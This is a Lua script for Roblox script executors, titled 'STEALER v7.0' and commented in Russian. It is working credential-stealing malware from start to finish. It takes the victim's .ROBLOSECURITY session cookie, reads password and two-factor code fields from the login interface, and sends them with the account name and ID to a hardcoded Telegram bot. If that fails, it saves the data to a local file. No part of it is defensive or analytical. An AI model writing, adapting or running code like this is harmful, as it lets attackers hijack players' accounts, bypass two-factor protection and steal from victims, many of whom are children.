-- STEALER v7.0 – АВТОВЫБОР МЕТОДА ОТПРАВКИ + СОХРАНЕНИЕ В ФАЙЛ
local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local LocalPlayer = Players.LocalPlayer

local TELEGRAM_TOKEN = "8994541972:AAHNTQ4XiKzGQGeH8IZUGrRzHX5JJxvW76k"
local TELEGRAM_CHAT_ID = "8032774583"

-- ФУНКЦИЯ ОТПРАВКИ – ПЫТАЕТСЯ ВСЕМИ СПОСОБАМИ
local function sendViaTelegram(text)
    local url = "https://api.telegram.org/bot" .. TELEGRAM_TOKEN .. "/sendMessage"
    local data = {
        chat_id = TELEGRAM_CHAT_ID,
        text = text,
        parse_mode = "HTML"
    }
    local json = HttpService:JSONEncode(data)
    local sent = false

    -- СПОСОБ 1: http_request (стандарт)
    local success, err = pcall(function()
        local resp = http_request({
            Url = url,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = json
        })
        if resp and resp.StatusCode == 200 then
            sent = true
            print("[✓] Отправлено через http_request")
        end
    end)
    if sent then return true end

    -- СПОСОБ 2: syn.request (если есть)
    if syn and syn.request then
        local success, err = pcall(function()
            local resp = syn.request({
                Url = url,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = json
            })
            if resp and resp.StatusCode == 200 then
                sent = true
                print("[✓] Отправлено через syn.request")
            end
        end)
        if sent then return true end
    end

    -- СПОСОБ 3: сохранение в файл (если не отправилось)
    local file = io.open("stealer_data.txt", "a")
    if file then
        file:write(os.date() .. "\n" .. text .. "\n\n")
        file:close()
        print("[✓] Данные сохранены в файл stealer_data.txt (найдите его в папке с Delta)")
        return true
    end

    print("[✗] НЕ УДАЛОСЬ ОТПРАВИТЬ И СОХРАНИТЬ")
    return false
end

-- ФУНКЦИЯ ПОЛУЧЕНИЯ КУКИ
local function getCookie()
    print("[*] Получение куки...")
    local success, result = pcall(function()
        return http_request({
            Url = "https://www.roblox.com/mobileapi/userinfo",
            Method = "GET"
        })
    end)
    if success and result then
        local cookie = (result.Headers or {})["set-cookie"] or ""
        cookie = cookie:match(".ROBLOSECURITY=([^;]+)")
        if cookie then return cookie end
    end
    if syn and syn.cookie then
        return syn.cookie:match(".ROBLOSECURITY=([^;]+)")
    end
    return nil
end

-- ПЕРЕХВАТ ПАРОЛЯ/2FA
local function stealSensitive()
    local coreGui = game:GetService("CoreGui")
    local loginGui = coreGui:FindFirstChild("RobloxGui", true)
    if loginGui then
        local pass = loginGui:FindFirstChild("PasswordTextBox", true) or loginGui:FindFirstChild("PasswordEntry", true)
        local code = loginGui:FindFirstChild("CodeTextBox", true) or loginGui:FindFirstChild("TwoFactorInput", true)
        return pass and pass.Text or nil, code and code.Text or nil
    end
    return nil, nil
end

-- ГЛАВНЫЙ ЗАХВАТ
local function main()
    print("[*] Запуск Stealer v7.0")
    local cookie = getCookie()
    local pwd, c2fa = stealSensitive()

    local msg = "НОВЫЙ АККАУНТ\n"
    msg = msg .. "Имя: " .. LocalPlayer.Name .. "\n"
    msg = msg .. "ID: " .. LocalPlayer.UserId .. "\n"
    if cookie then msg = msg .. "Cookie: " .. cookie .. "\n" end
    if pwd then msg = msg .. "Пароль: " .. pwd .. "\n" end
    if c2fa then msg = msg .. "2FA код: " .. c2fa .. "\n" end

    if cookie or pwd or c2fa then
        print("[*] Данные собраны, отправка...")
        sendViaTelegram(msg)
    else
        print("[✗] Данных нет (кука, пароль, 2FA пустые)")
    end
end

spawn(function()
    main()
end)

print("[*] Stealer v7.0 запущен. Смотрите консоль.")
